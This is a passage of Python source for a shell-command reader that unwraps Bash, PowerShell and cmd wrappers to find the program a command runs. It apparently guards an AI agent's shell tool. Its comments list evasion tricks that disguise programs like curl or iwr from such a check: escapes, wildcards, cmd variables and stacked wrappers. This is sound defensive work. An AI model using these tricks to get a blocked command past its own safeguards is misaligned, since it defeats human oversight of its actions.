    if value > 0x10FFFF or 0xD800 <= value <= 0xDFFF:
        return ""
    character = chr(value)
    return "" if value < 0x20 or 0x7F <= value < 0xA0 else character


def _powershell_words(segment: str, quoting: bool = False) -> tuple[list[str], list[str]]:
    """The words of one PowerShell simple command (quotes and backtick escapes removed), and its targets.
    quoting: as for _bash_words."""
    return _redirections(_powershell_word_list(segment, quoting), attached=True)


def _powershell_word_list(segment: str, quoting: bool = False) -> list[str]:
    """The words of a PowerShell text, quotes and backtick escapes removed (redirection operators kept).
    quoting: each character that was quoted or escaped keeps a mark of how (_LITERAL, _DOUBLE_QUOTED)."""
    def marked(text: str, mark: str) -> str:
        return "".join(mark + ch for ch in text) if quoting else text

    words: list[str] = []
    current: list[str] = []
    started = False
    i, n = 0, len(segment)
    while i < n:
        c = segment[i]
        if c.isspace():
            if started:
                words.append("".join(current))
                current, started = [], False
            i += 1
            continue
        started = True
        if c == "`" and i + 1 < n:
            current.append(marked(segment[i + 1], _LITERAL))
            i += 2
        elif c == "'":
            end = _powershell_single_quote_end(segment, i)
            current.append(marked(segment[i + 1:end - 1].replace("''", "'"), _LITERAL))
            i = end
        elif c == '"':
            i += 1
            while i < n and not (segment[i] == '"' and segment[i + 1:i + 2] != '"'):
                escape = _UNICODE_ESCAPE.match(segment, i) if segment[i] == "`" else None
                character = _escaped_character(escape.group(1)) if escape else ""
                if character:
                    current.append(marked(character, _LITERAL))  # "`u{69}wr" is iwr to PowerShell 6 and later
                    i = escape.end()
                elif segment[i] in '`"' and i + 1 < n:
                    current.append(marked(segment[i + 1], _LITERAL))
                    i += 2
                else:
                    current.append(marked(segment[i], _DOUBLE_QUOTED))
                    i += 1
            i += 1
        else:
            current.append(c)
            i += 1
    if started:
        words.append("".join(current))
    return words


# ---- simple commands -----------------------------------------------------------------------

# Words that start a Bash compound command or a group, and come before its first program; also after a
# wrapper ("time { curl x; }", "time ! curl x"). "time" is a wrapper below, so that its -p is not taken for
# the program. "function" is followed by the function's name, and "coproc" by the coprocess's name when a
# compound command follows (coproc NAME { curl x; }): neither name is the program.
_KEYWORDS = frozenset({"if", "then", "else", "elif", "fi", "do", "done", "while", "until", "{", "}", "!",
                       "coproc", "[[", "]]", "function"})
_COMPOUND_STARTS = frozenset({"{", "while", "until", "if", "for", "select", "case", "[["})
# Commands whose words are not a program to run: a loop header lists values.
_HEADERS = frozenset({"for", "select", "case", "in", "esac"})
_ASSIGNMENT = LazyPattern(r"[A-Za-z_][A-Za-z0-9_]*(\[[^\]]*\])?\+?=")
# Programs that run the program named after them, and their options that take a value.
_WRAPPERS: dict[str, frozenset[str]] = {
    "sudo": frozenset({"-u", "-g", "-C", "-D", "-h", "-p", "-r", "-t", "-U", "-a", "-c", "-R", "-T", "--user",
                       "--group", "--chdir", "--auth-type", "--close-from", "--login-class", "--host", "--prompt",
                       "--chroot", "--role", "--command-timeout", "--type", "--other-user"}),
    "doas": frozenset({"-u", "-C", "-a"}),
    "nohup": frozenset(),
    "nice": frozenset({"-n", "--adjustment"}),
    "ionice": frozenset({"-c", "-n", "-p", "-P", "-u", "--class", "--classdata", "--pid", "--pgid", "--uid"}),
    "time": frozenset({"-f", "-o", "--format", "--output-file"}),
    "timeout": frozenset({"-s", "-k", "--signal", "--kill-after"}),
    "exec": frozenset({"-a"}),
    "command": frozenset(),
    "builtin": frozenset(),
    "env": frozenset({"-u", "-C", "-a", "-P", "-L", "-U", "--unset", "--chdir", "--argv0", "--env0-from",
                      "--quoting-style"}),
    "xargs": frozenset({"-I", "-n", "-P", "-d", "-E", "-L", "-s", "-a", "-J", "-R", "-S", "--max-args",
                        "--max-procs", "--delimiter", "--arg-file", "--max-chars", "--process-slot-var"}),
    "stdbuf": frozenset({"-i", "-o", "-e", "--input", "--output", "--error"}),
    "chronic": frozenset(),  # moreutils: chronic [-ev] COMMAND
    "setsid": frozenset(),
    "unbuffer": frozenset(),
    "strace": frozenset({
        "-a", "-b", "-e", "-E", "-I", "-o", "-O", "-p", "-P", "-s", "-S", "-u", "-U", "-X", "--columns",
        "--detach-on", "--env", "--interruptible", "--stack-trace-frame-limit", "--syscall-limit", "--output",
        "--summary-syscall-overhead", "--attach", "--trace-path", "--string-limit", "--summary-sort-by", "--user",
        "--summary-columns", "--const-print-style", "--argv0", "--color", "--trace", "--trace-fds", "--abbrev",
        "--verbose", "--raw", "--signals", "--status", "--read", "--write", "--fault", "--inject", "--kvm",
        "--decode-pids"}),
    "watch": frozenset({"-n", "-q", "-s", "--interval", "--equexit", "--shotsdir"}),
    "busybox": frozenset(),  # busybox wget ...: read by _busybox_applet
    "toybox": frozenset(),  # since 0.69: Android's busybox, read the same way
    "corepack": frozenset(),  # corepack pnpm add ...
    "chroot": frozenset({"--userspec", "--groups"}),  # then the new root folder
    "flock": frozenset({"-w", "--wait", "--timeout", "-E", "--conflict-exit-code", "--start", "--length",
                        "--fd", "-c", "--command"}),  # then the lock file
    "parallel": frozenset({"-j", "--jobs", "-S", "--sshlogin", "-a", "--arg-file", "--delay", "-n", "-N",
                           "--max-args", "-I", "--timeout", "--joblog", "--results", "-d", "--delimiter", "-E"}),
    "&": frozenset(),  # PowerShell's call operator
    ".": frozenset(),  # PowerShell's dot-sourcing (only there: in Bash "." reads a script file)
    "call": frozenset(),  # cmd
    "start": frozenset({"/d", "/affinity", "/node"}),  # cmd; its options start with "/"
    "runas": frozenset(),  # Windows: runas /user:x "curl ..."
    "start-process": frozenset({"-argumentlist", "-workingdirectory", "-verb", "-windowstyle", "-credential",
                                "-redirectstandardoutput", "-redirectstandardinput", "-redirectstandarderror"}),
    "saps": frozenset({"-argumentlist", "-workingdirectory", "-verb", "-windowstyle"}),
    # Windows launchers: wsl runs a Linux program (through its shell, unless -e), conhost and winpty a console one.
    "wsl": frozenset({"-d", "--distribution", "-u", "--user", "--cd", "--shell-type", "--distribution-id"}),
    "conhost": frozenset({"--width", "--height", "--signal", "--server", "--feature", "--vtmode"}),
    "winpty": frozenset(),
    # Programs that run another one through a proxy, as another user or as a service.
    "torsocks": frozenset({"-u", "-p", "-a", "-P", "--user", "--pass", "--address", "--port"}),
    "proxychains": frozenset({"-f"}),
    "proxychains4": frozenset({"-f"}),
    "pkexec": frozenset({"--user", "-u"}),
    "systemd-run": frozenset({
        "-u", "--unit", "-p", "--property", "-E", "--setenv", "-M", "--machine", "-H", "--host", "-C", "--capsule",
        "--uid", "--gid", "--nice", "--slice", "--description", "--working-directory", "--root-directory",
        "--expand-environment", "--path-property", "--socket-property", "--timer-property", "--service-type",
        "--on-active", "--on-boot", "--on-startup", "--on-unit-active", "--on-unit-inactive", "--on-calendar",
        "--output", "--job-mode", "--background", "--json"}),
    # Sandboxes read by their own rules (_bwrap_program, _firejail_program): bwrap's options take zero to
    # three words each and are never shortened; firejail's are one word each, a value stuck on with "=".
    "bwrap": frozenset(),
    "firejail": frozenset(),
    # macOS' launchd: read by its own rule (_launchctl_program), which knows the subcommands that run a program.
    "launchctl": frozenset(),
}
# The wrappers whose options are ALL known here, each with its options that take no value; _WRAPPERS has
# the ones that take one. Read on 2026-12-08 in each program's own source or manual: sudo's parse_args.c
# (and the three options Windows' own sudo adds, from its main.rs), OpenBSD's and OpenDoas' doas.c, GNU
# coreutils' env.c, nice.c, timeout.c, stdbuf.c, nohup.c and chroot.c, FreeBSD's env(1) and xargs(1) for the
# options macOS and the BSDs add (env -P, -L, -U; xargs -J, -R, -S), util-linux' ionice.c, setsid.c and
# flock.c, findutils 4.10's xargs --help, and moreutils' chronic(1). An option of one of these that is in
# neither table is one the reader does not know: the word after it may be its value or the program, so the
# line is unreadable (_wrapper_option_words). Before, such an option was taken to have no value, and
# "sudo -R /srv curl x" was read as running a program named "srv". Read the same day: GNU time's time.c and
# FreeBSD's time(1), strace's strace.c, procps' watch.c, polkit's pkexec.c, the torsocks script,
# proxychains-ng's main.c and expect's unbuffer script. Read on 2026-12-09: systemd-run(1) and its
# option table (getopt_long with "+", so its options end at the program), and flock(1), whose -c, --command
# runs a command with the shell as the text after the lock file does. bwrap, firejail and busybox are read
# whole by rules of their own (_bwrap_program, _firejail_program, _busybox_applet). The other wrappers are
# read as before: Bash's own exec, command and builtin refuse an option they do not know, and no list of
# parallel's (GNU's manual could not be read whole), corepack's, winpty's, wsl's, conhost's, start's and
# runas' options was read whole.
_WRAPPER_FLAGS: dict[str, frozenset[str]] = {
    "sudo": frozenset({"-A", "-B", "-b", "-E", "-e", "-H", "-i", "-K", "-k", "-l", "-N", "-n", "-P", "-S", "-s",
                       "-V", "-v", "--askpass", "--bell", "--background", "--preserve-env", "--edit", "--set-home",
                       "--login", "--remove-timestamp", "--list", "--preserve-groups", "--shell", "--validate",
                       "--help", "--reset-timestamp", "--no-update", "--non-interactive", "--stdin", "--version",
                       "--new-window", "--disable-input", "--inline"}),
    "doas": frozenset({"-L", "-n", "-s"}),
    "nohup": frozenset({"--help", "--version"}),
    "nice": frozenset({"--help", "--version"}),
    "ionice": frozenset({"-t", "-V", "-h", "--ignore", "--help", "--version"}),
    "timeout": frozenset({"-f", "-p", "-q", "-v", "--foreground", "--preserve-status", "--quiet", "--verbose",
                          "--help", "--version"}),
    "env": frozenset({"-i", "-0", "-v", "--ignore-environment", "--null", "--debug", "--list-signal-handling",
                      "--block-signal", "--default-signal", "--ignore-signal", "--help", "--version"}),
    "xargs": frozenset({"-0", "-o", "-p", "-r", "-t", "-x", "--null", "--open-tty", "--interactive",
                        "--no-run-if-empty", "--verbose", "--show-limits", "--exit", "--eof", "--replace",
                        "--max-lines", "--help", "--version"}),
    "stdbuf": frozenset({"--help", "--version"}),
    "chronic": frozenset({"-e", "-v"}),
    "setsid": frozenset({"-c", "-f", "-w", "-V", "-h", "--ctty", "--fork", "--wait", "--version", "--help"}),
    "chroot": frozenset({"--skip-chdir", "--help", "--version"}),
    "time": frozenset({"-a", "-h", "-l", "-p", "-q", "-v", "-V", "--append", "--help", "--portability", "--quiet",
                       "--verbose", "--version"}),
    "strace": frozenset({
        "-A", "-c", "-C", "-d", "-D", "-f", "-F", "-h", "-i", "-k", "-n", "-N", "-q", "-r", "-t", "-T", "-v", "-V",
        "-w", "-x", "-y", "-Y", "-z", "-Z", "--output-append-mode", "--summary-only", "--summary", "--debug",
        "--daemonize", "--daemonised", "--daemonized", "--follow-forks", "--output-separately", "--help",
        "--instruction-pointer", "--kill-on-exit", "--stack-trace", "--stack-traces", "--syscall-number",
        "--arg-names", "--relative-timestamps", "--absolute-timestamps", "--timestamps", "--syscall-times",
        "--no-abbrev", "--version", "--summary-wall-clock", "--strings-in-hex", "--pidns-translation",
        "--successful-only", "--failed-only", "--failing-only", "--seccomp-bpf", "--tips", "--always-show-pid",
        "--hyperlink", "--namespace", "--quiet", "--silent", "--silence", "--decode-fds", "--secontext"}),
    "watch": frozenset({"-b", "-c", "-C", "-e", "-f", "-g", "-h", "-p", "-r", "-t", "-v", "-w", "-x", "--color",
                        "--no-color", "--differences", "--help", "--beep", "--errexit", "--follow", "--chgexit",
                        "--exec", "--precise", "--no-rerun", "--no-title", "--no-wrap", "--version"}),
    "pkexec": frozenset({"--help", "--version", "--disable-internal-agent", "--keep-cwd"}),
    "torsocks": frozenset({"-h", "-i", "-d", "-q", "--help", "--isolate", "--debug", "--quiet", "--shell",
                           "--version"}),
    "proxychains": frozenset({"-q", "--help"}),
    "proxychains4": frozenset({"-q", "--help"}),
    "unbuffer": frozenset({"-p"}),
    "flock": frozenset({"-s", "-e", "-x", "-n", "-o", "-F", "-u", "-h", "-V", "--shared", "--exclusive",
                        "--unlock", "--nonblocking", "--nb", "--close", "--no-fork", "--verbose", "--fcntl",
                        "--help", "--version"}),
    "systemd-run": frozenset({
        "-h", "-r", "-t", "-T", "-P", "-q", "-v", "-G", "-d", "-S", "-R", "--help", "--version", "--user",
        "--system", "--scope", "--slice-inherit", "--remain-after-exit", "--send-sighup", "--wait", "--tty",
        "--pty", "--pty-late", "--pipe", "--quiet", "--verbose", "--on-timezone-change", "--on-clock-change",
        "--no-block", "--no-ask-password", "--collect", "--same-dir", "--shell", "--ignore-failure", "--no-pager",
        "--same-root-dir"}),
}
# Their one-letter options whose value, if they have one, is the rest of their own word and never the next
# word: xargs -e[eof], -i[replace] and -l[max-lines], and watch -d[permanent].
_WRAPPER_LETTERS_WITH_ATTACHED_VALUE = {"xargs": "eil", "watch": "d"}
# nice's old way of giving the adjustment: -5, --5 (which is -(-5)) and -+5 (nice.c).
_NICE_ADJUSTMENT = LazyPattern(r"-[-+]?[0-9]+")
# PowerShell's Start-Process (and saps, start): read by _start_process, which knows its parameters.
# Since 0.69: GNU timeout as macOS' coreutils name it ("brew install coreutils"), read as timeout.
_WRAPPERS["gtimeout"] = _WRAPPERS["timeout"]
_WRAPPER_FLAGS["gtimeout"] = _WRAPPER_FLAGS["timeout"]
_LAUNCHERS = frozenset({"start-process", "saps"})
# Wrappers whose own options may run a command too (systemd-run -p ExecStartPre=...): each is kept as a
# command of its own, with those options as its words, beside the program it runs (_option_command_texts).
_WRAPPERS_KEPT = frozenset({"systemd-run", "launchctl"})
# Wrappers followed by one word that is not the program: timeout's duration, chroot's root, flock's lock file.
_WRAPPERS_WITH_A_VALUE = frozenset({"timeout", "gtimeout", "chroot", "flock"})
# Wrappers that take NAME=value words before the program and set them for it: env, and sudo, whose
# parse_args.c takes one wherever it stands among the options.
_WRAPPERS_THAT_SET_VARIABLES = frozenset({"env", "sudo"})
# Wrappers whose options start with "/" (cmd's start, runas).
_SLASH_OPTION_WRAPPERS = frozenset({"start", "runas"})
# The options of a wrapper (or of git and make) that name the folder the program runs in. Case counts
# (git -c is a setting, git -C a folder), except for cmd's and PowerShell's own options. git's
# --work-tree is one of them: it names the folder a checkout or a restore writes its files into.
_CHDIR_OPTIONS = {
    "env": ("-C", "--chdir"), "sudo": ("-D", "--chdir"), "wsl": ("--cd",), "git": ("-C", "--work-tree"),
    "make": ("-C", "--directory"), "start": ("/d",), "start-process": ("-workingdirectory",),
    "saps": ("-workingdirectory",), "systemd-run": ("--working-directory",),
}
_CASELESS_OPTIONS = frozenset({"start", "start-process", "saps"})
_STRIPPED_EXTENSIONS = (".exe", ".cmd", ".bat", ".ps1")
# What makes Bash expand a program's name into another one: *, ?, {a,b} or {a..b}; and [...], which
# _check_program_word looks for without a pattern (a pattern would scan the rest of the word from every "[").
_BASH_PATTERN = LazyPattern(r"[*?]|\{[^{}]*(,|\.\.)[^{}]*\}")
# A variable of cmd in a program's name: %name% (with its :~0,2 and :a=b forms) and the delayed !name!.
_CMD_VARIABLE = LazyPattern(r"%[^%\s]+%|![^!\s]+!")


def _program_name(word: str) -> str:
    """The program a word names: its last path part, lowercased, without .exe/.cmd/.bat/.ps1."""
    name = _last_part(word).lower()
    for extension in _STRIPPED_EXTENSIONS:
        if name.endswith(extension) and len(name) > len(extension):
            return name[:-len(extension)]
    return name


def _last_part(word: str) -> str:
    return re.split(r"[\\/]", word)[-1]


def _runtime_chosen(word: str) -> bool:
    """True if the word that names the program holds a variable, a command's output or a ( ) group."""
    return _SUBST in word or _GROUP in word or "$" in word or "`" in word


# A "name=value" where a program word is expected, quoted key and all ("a=$i", "'Set-Content:Force'=$true"):
# PowerShell has no such statement, and an entry of a one-line hashtable is what it is (_check_program_word).
_POWERSHELL_PAIR = LazyPattern(r"""(['"]?)[A-Za-z_][\w.:\- ]*\1=""")


def _check_program_word(word: str, shell: str) -> None:
    """Refuse (Unreadable) a program word whose program is only known when the command runs.

    A word with spaces in it was quoted: a path with spaces ("C:\\Program
    Files\\x\\curl.exe"), or a command text that env -S, watch and the like
    run, which _inner_commands reads as a command line too. Its folders may hold
    a variable ("$DIR/tool"), but not its last part; quoted, it holds no wildcards.

    A "name=value" standing where a program goes is an entry of a PowerShell hashtable written on one
    line, whose ";" the reader has already taken for the end of a statement ("$h = @{a=$i; b=2}"). Such
    a line cannot be placed, and that is what the operator is told: before, a hashtable whose values
    held a variable was reported as a program chosen when the command runs, which it never was.
    """
    if shell == "powershell" and _POWERSHELL_PAIR.match(word) and _runtime_chosen(word):
        raise Unreadable("a 'name=value' stands where a program goes, as an entry of a hashtable written "
                         "on one line does once its ';' has been read as the end of a statement")
    if shell != "powershell" and (word.startswith("=") or _CMD_VARIABLE.search(_last_part(word))):
        # zsh (which Claude Code's Bash tool may run) expands =curl to curl's path, and cmd, whose text is
        # read as Bash's, expands %name% and !name!: "set a=cu&& call %a%rl x" runs curl.
        raise Unreadable("the program is chosen when the command runs (zsh's =name, or cmd's %name% or !name!)")
    if any(ch.isspace() for ch in word):
        if _runtime_chosen(_last_part(word)):
            raise Unreadable("the program is chosen when the command runs (a variable or a command's output)")
        return
    if _runtime_chosen(word):
        raise Unreadable("the program is chosen when the command runs (a variable or a command's output)")
    if shell == "powershell":
        wildcard = "*" in word or "?" in word and word != "?"  # "?" alone is Where-Object
    else:
        bracket = word.find("[")
        wildcard = bool(_BASH_PATTERN.search(word)) or bracket >= 0 and word.find("]", bracket + 1) > 0
    if wildcard:
        # /???/cur? and {curl,x} are curl to the shell.
        raise Unreadable("the program's name holds a wildcard or a brace expansion, which the shell expands")


@dataclass(frozen=True)
class _Peeled:
    """What the wrappers peeled off before a program runner said of the program it runs (_simple_commands)."""

    count: int
    chdir: tuple[str, ...]
    fed: str | None
    feeder: str
    relined: bool
    places: list[int]  # places read as a runner's program so far in this segment, shared by every reading


def _simple_commands(words: list[str], targets: list[str], shell: str, pipeline: int,
                     position: int, groups: tuple[str, ...] = (), peeled_off: _Peeled | None = None) -> list[_Command]:
    """The command (or commands) one segment runs: assignments, keywords and wrappers peeled off.

    A program runner (_places_of_the_program) whose program may stand in more than one place gives one
    command for each place, and itself with its own words: the readings add up.
    """
    rest = list(words)
    if peeled_off is None:
        if shell == "powershell":
            rest = _powershell_statement(rest)
        rest = _strip_keywords(rest, shell)
        peeled_off = _Peeled(0, (), None, "", False, [0])
    else:
        rest = _strip_keywords(rest, shell, after_wrapper=True)

    chdir: list[str] = list(peeled_off.chdir)
    fed: str | None = peeled_off.fed
    feeder = peeled_off.feeder  # xargs or parallel, the program that set `fed`
    relined = peeled_off.relined

    def command(program: str, after: list[str], written: str = "") -> _Command:
        return _Command(program, tuple(after), tuple(targets), shell, pipeline, position, written, groups,
                        tuple(chdir), fed, relined)

    if not rest:
        return [command("", [])] if (targets or groups) and peeled_off.count == 0 else []
    peeled = peeled_off.count
    kept: list[_Command] = []  # wrappers kept as commands of their own, for what their options run
    while rest:
        word = rest[0]
        if word in _HEADERS:
            return [*kept, command("", rest[1:])]
        if shell == "powershell" and peeled == 0 and (word[:1] in ("$", "[", "@") or word == _GROUP):
            # An expression ($x.Method(), [Type]::Call(), (...).Length), not a program to run.
            return [command("", rest)]
        _check_program_word(word, shell)
        name = _program_name(word)
        if shell == "powershell" and name == "start":
            name = "start-process"  # in PowerShell, start is Start-Process
        ran = _nix_run(rest[1:]) if name == "nix" else None
        places = _places_of_the_program(name, rest[1:])
        if ran is not None:
            # Read besides the places a nix shell or develop runs its program in, never in their stead.
            if peeled >= _MAX_WRAPPERS:
                raise Unreadable(f"it stacks more than {_MAX_WRAPPERS} wrappers before the program")
            context = _Peeled(peeled + 1, tuple(chdir), fed, feeder, relined, peeled_off.places)
            found = [command(name, rest[1:], word),
                     *_simple_commands(ran, targets, shell, pipeline, position, groups, context)]
            for place in places:
                context.places[0] += 1
                if context.places[0] > _MAX_PLACES_IN_A_SEGMENT:
                    raise Unreadable(f"the programs its runners run may stand in more than "
                                     f"{_MAX_PLACES_IN_A_SEGMENT} places of its words")
                found.extend(_simple_commands(rest[1 + place:], targets, shell, pipeline, position, groups, context))
            return [*kept, *found]
        if places:
            if peeled >= _MAX_WRAPPERS:
                raise Unreadable(f"it stacks more than {_MAX_WRAPPERS} wrappers before the program")
            found = [command(name, rest[1:], word)]  # the runner itself: "uv run --with x" installs x
            context = _Peeled(peeled + 1, tuple(chdir), fed, feeder, relined, peeled_off.places)
            for place in places:
                context.places[0] += 1
                if context.places[0] > _MAX_PLACES_IN_A_SEGMENT:
                    raise Unreadable(f"the programs its runners run may stand in more than "
                                     f"{_MAX_PLACES_IN_A_SEGMENT} places of its words")
                found.extend(_simple_commands(rest[1 + place:], targets, shell, pipeline, position, groups, context))
            return [*kept, *found]
        if name not in _WRAPPERS or (name == "." and shell != "powershell"):
            break
        if peeled >= _MAX_WRAPPERS:
            # Past the bound the real program is never looked at: taking the wrapper for it would read
            # "nice nice ... curl x" as a harmless command.
            raise Unreadable(f"it stacks more than {_MAX_WRAPPERS} wrappers before the program")
        found = _start_process(rest[1:]) if name in _LAUNCHERS else _after_wrapper(name, rest[1:])
        if found is None:  # "env" alone, "command -v curl": the wrapper is the program
            break
        rest, options = found
        if name in _WRAPPERS_KEPT:
            kept.append(command(name, options, word))
        chdir.extend(_chdir_values(name, options))
        if name in ("xargs", "parallel"):
            fed, feeder = _placeholder(name, options), name
        relined = relined or name == "wsl" and not any(option.lower() in ("-e", "--exec") for option in options)
        peeled += 1
        rest = _strip_keywords(rest, shell, after_wrapper=True)  # time { curl x; }, time ! curl x
    if not rest:
        return kept
    if fed and _from_the_input(rest[0], fed, feeder):
        raise Unreadable(f"the program is taken from the input ({feeder} puts what it is given in its place)")
    program = _program_name(rest[0])
    if program == "git":
        chdir.extend(_chdir_values(program, _leading_options(rest[1:], _GIT_OPTIONS_WITH_VALUE)))
    elif program == "make":
        chdir.extend(_chdir_values(program, rest[1:]))
    return [*kept, command(program, rest[1:], rest[0])]


def _strip_keywords(rest: list[str], shell: str, after_wrapper: bool = False) -> list[str]:
    """Drop the keywords, assignments and names before a command's program: "! time { curl x" runs curl, and
    so do "function f { curl x" and "coproc NAME { curl x" (when f or NAME runs).

    After a wrapper, an assignment with a space in it is kept: it is a quoted
    command text (watch 'A=1 curl x', env -S 'A=1 curl x'), read as a command line.
    """
    while rest and (rest[0] in _KEYWORDS or shell == "bash" and _ASSIGNMENT.match(rest[0]) and not (
            after_wrapper and any(ch.isspace() for ch in rest[0]))):
        keyword = rest.pop(0)
        if keyword == "function" and rest:
            rest.pop(0)  # the function's name
        elif keyword == "coproc" and len(rest) > 1 and rest[1] in _COMPOUND_STARTS:
            rest.pop(0)  # the coprocess's name
        if shell == "powershell" and rest and rest[0] == _GROUP:
            rest.pop(0)  # the condition of if ( ... ) or while ( ... ), read as commands of its own
    return rest


def _leading_options(words: list[str], with_value: frozenset[str]) -> list[str]:
    """The options (and their values) before a program's first word that is not an option."""
    i = 0
    while i < len(words) and words[i].startswith("-") and words[i] != "-":
        i += 2 if words[i] in with_value else 1
    return words[:i]


def _chdir_values(name: str, options: list[str]) -> list[str]:
    """The folders a wrapper's (or git's, make's) options make the program run in: env -C x, sudo --chdir=x."""
    names = _CHDIR_OPTIONS.get(name, ())
    found = []
    for index, option in enumerate(options):
        spelled = option.lower() if name in _CASELESS_OPTIONS else option
        for wanted in names:
            if spelled == wanted and index + 1 < len(options):
                found.append(options[index + 1])
            elif spelled.startswith((wanted + "=", wanted + ":")) or (
                    len(wanted) == 2 and len(spelled) > 2 and spelled.startswith(wanted)):
                found.append(option[len(wanted):].lstrip("=:"))  # --chdir=x, -Cx
    return found


def _placeholder(name: str, options: list[str]) -> str:
    """The text xargs -I (or parallel) replaces with each input in the command; "" when xargs adds it at the end."""
    for index, option in enumerate(options):
        if option == "-I" and index + 1 < len(options):
            return options[index + 1]
        if option.startswith("-I") and len(option) > 2:
            return option[2:]
        if name == "xargs" and option in ("-i", "--replace"):
            return "{}"
        if name == "xargs" and option.startswith("-i"):
            return option[2:]
        if name == "xargs" and option.startswith("--replace="):
            return option.partition("=")[2]
    return "{}" if name == "parallel" else ""


# What parallel puts in the place of a replacement string: {}, {.}, {/}, {//}, {/.}, {#}, {%}, {1} ... A
# program word holding a "{" before a "}" may be one of them.
_PARALLEL_REPLACEMENT = LazyPattern(r"\{[^}]*\}")


def _from_the_input(word: str, placeholder: str, feeder: str) -> bool:
    """Whether the program word of a command xargs -I or parallel runs is (or holds) the text they replace
    with each input ("xargs -I{} {} https://x", "parallel {} https://x"): the program is then whatever the
    input names. A find -exec is the same with "{}" (_inner_commands). A quoted command text ("curl {}"
    for parallel) is told by its own first word: the placeholder after it is one of its words."""
    word = word.split()[0] if word.strip() else word
    if placeholder in word:
        return True
    return feeder in ("parallel", "fd") and bool(_PARALLEL_REPLACEMENT.search(word))  # fd's {/}, {.} ...


def _powershell_statement(words: list[str]) -> list[str]:
    """Drop an assignment from the start of a PowerShell statement: "$x = iwr ..." runs iwr."""
    if len(words) >= 2 and words[0].startswith("$") and re.fullmatch(r"[-+*/%]?=", words[1]):
        return words[2:]
    if words and re.fullmatch(r"\$[\w:{}.]+[-+*/%]?=", words[0]):
        return words[1:]
    return words


def _after_wrapper(name: str, words: list[str]) -> tuple[list[str], list[str]] | None:
    """The words from the wrapped program on, and the wrapper's own words before them; None when the
    wrapper runs nothing itself.

    env -S 'curl x' and flock f -c 'curl x' give a command text as one word: it
    becomes the program word, which _inner_commands reads as a command line.
    """
    if name in _SANDBOX_READERS:
        return _SANDBOX_READERS[name](words)
    takes_value = _WRAPPERS[name]
    if name == "command" and words and words[0] in ("-v", "-V"):
        return None
    slash_options = name in _SLASH_OPTION_WRAPPERS
    whole = name in _WRAPPER_FLAGS  # every option of it is known: one that is not is unreadable
    ended = False  # past a "--", after which nothing is an option
    i = 0
    while i < len(words):
        word = words[i]
        lowered = word.lower()
        if name in _WRAPPERS_THAT_SET_VARIABLES and _ASSIGNMENT.match(word):
            i += 1  # env A=1 curl, sudo A='x y' curl: settings for the program
        elif ended:
            break
        elif name == "env" and word == "-":
            i += 1  # "A mere - implies -i" (env --help)
        elif name == "env" and (word in ("-S", "--split-string") or word.startswith(("-S", "--split-string="))):
            # env -S 'curl x' splits the text into the program and its words.
            if word in ("-S", "--split-string"):
                return (words[i + 1:], words[:i + 1]) if words[i + 1:] else None
            return [word[2:] if word.startswith("-S") else word.partition("=")[2], *words[i + 1:]], words[:i + 1]
        elif lowered.startswith("-") and lowered != "-" or slash_options and lowered.startswith("/") and lowered != "/":
            if name in ("start-process", "saps") and "-filepath".startswith(lowered) and len(lowered) > 1:
                return (words[i + 1:], words[:i + 1]) if words[i + 1:] else None
            # Case counts for Unix options (xargs -I {} takes a value, -i does not); not for cmd's and PowerShell's.
            if whole:
                ended = word == "--"
                i += _wrapper_option_words(name, word)
            else:
                i += 2 if word in takes_value or name in _CASELESS_OPTIONS and lowered in takes_value else 1
        else:
            break
    options = words[:i]
    if name in _WRAPPERS_WITH_A_VALUE and i < len(words):
        i += 1  # the duration, the new root or the lock file
    if name == "start" and i < len(words) and (not words[i] or any(ch.isspace() for ch in words[i])):
        i += 1  # cmd's start takes a first quoted word as the window's title: start "" curl x
    if name == "flock":
        given = [value for option, value in _getopt(name, options, _FLOCK_OPTIONS).options
                 if option in ("-c", "--command") and value is not None]
        if given:  # flock -c 'curl x' f: the command text is the program word, as after the lock file
            if words[i:] or len(given) > 1:
                raise Unreadable("flock is given more than one command (-c and a program, or -c twice)")
            return given, words[:i]
        if words[i:i + 1] and words[i] in ("-c", "--command"):
            return (words[i + 1:i + 2], words[:i + 1]) if words[i + 1:i + 2] else None  # flock f -c 'curl x'
    return (words[i:], words[:i]) if words[i:] else None


def _wrapper_option_words(name: str, word: str) -> int:
    """How many words one option of a wrapper whose options are all known (_WRAPPER_FLAGS) takes: 1, or 2
    when its value is the word after it. A long option is taken by any start of its name that begins no
    other (they all read their words with getopt_long), a value may be stuck to its option (-uroot,
    --user=root), and one-letter options may share a word (-iu root). Unreadable for an option that is not
    one of the wrapper's: nothing says whether the word after it is its value or the program."""
    takes_value, flags = _WRAPPERS[name], _WRAPPER_FLAGS[name]
    if word == "--" or name == "nice" and _NICE_ADJUSTMENT.fullmatch(word):
        return 1
    if word.startswith("--"):
        written, equals, _ = word.partition("=")
        long_options = {option: option for option in (*takes_value, *flags) if option.startswith("--")}
        option = _long_option(name, written, long_options)
        if option is None:
            raise _unknown_option(name, word)
        return 2 if option in takes_value and not equals else 1
    attached = _WRAPPER_LETTERS_WITH_ATTACHED_VALUE.get(name, "")
    for at, letter in enumerate(word[1:], start=2):
        if letter in attached:
            break  # the rest of the word is its value
        if "-" + letter in takes_value:
            return 1 if word[at:] else 2  # -uroot, or -u root
        if "-" + letter not in flags:
            raise _unknown_option(name, word)
    return 1


def _unknown_option(name: str, word: str) -> Unreadable:
    return Unreadable(f"{name} is given an option the reader does not know ('{_shortened(word)}'): the word "
                      f"after it may be its value or the program")


class _Getopt(NamedTuple):
    """A program's options as GNU getopt_long reads them, each under every name it has: those that take a
    value (the rest of the word, "=value", or the next word), those that take none, and those whose value
    may only be stuck on (-t[file], --timing[=file]). A long option may be any start of its name that
    begins no other."""

    values: frozenset[str]
    flags: frozenset[str]
    optional: frozenset[str] = frozenset()
    permute: bool = True  # getopt's own order: options may follow the other words, up to a "--"


class _Parsed(NamedTuple):
    """What _getopt makes of a program's words."""

    options: list[tuple[str, str | None]]  # each option given, by its name in the table, and its value
    others: list[int]  # the places of the words that are no options (those after a "--" too), in order
    ended: int | None  # the place of the "--" that ended the options
    missing: bool  # the last option takes a value and was given none
    bare: list[int]  # the places of the words right after an option whose value may only be stuck on


def _getopt(program: str, words: list[str], table: _Getopt) -> _Parsed:
    """A program's words read as getopt_long reads them (see _Getopt). Unreadable for an option the table
    does not have: a later version may take a value with it, and nothing says which word that would be."""
    long_names = {name: name for name in (*table.values, *table.flags, *table.optional) if name.startswith("--")}
    options: list[tuple[str, str | None]] = []
    others: list[int] = []
    bare: list[int] = []
    ended: int | None = None
    missing = False
    i = 0
    while i < len(words):
        at, word = i, words[i]
        i += 1
        if word == "--":
            ended = at
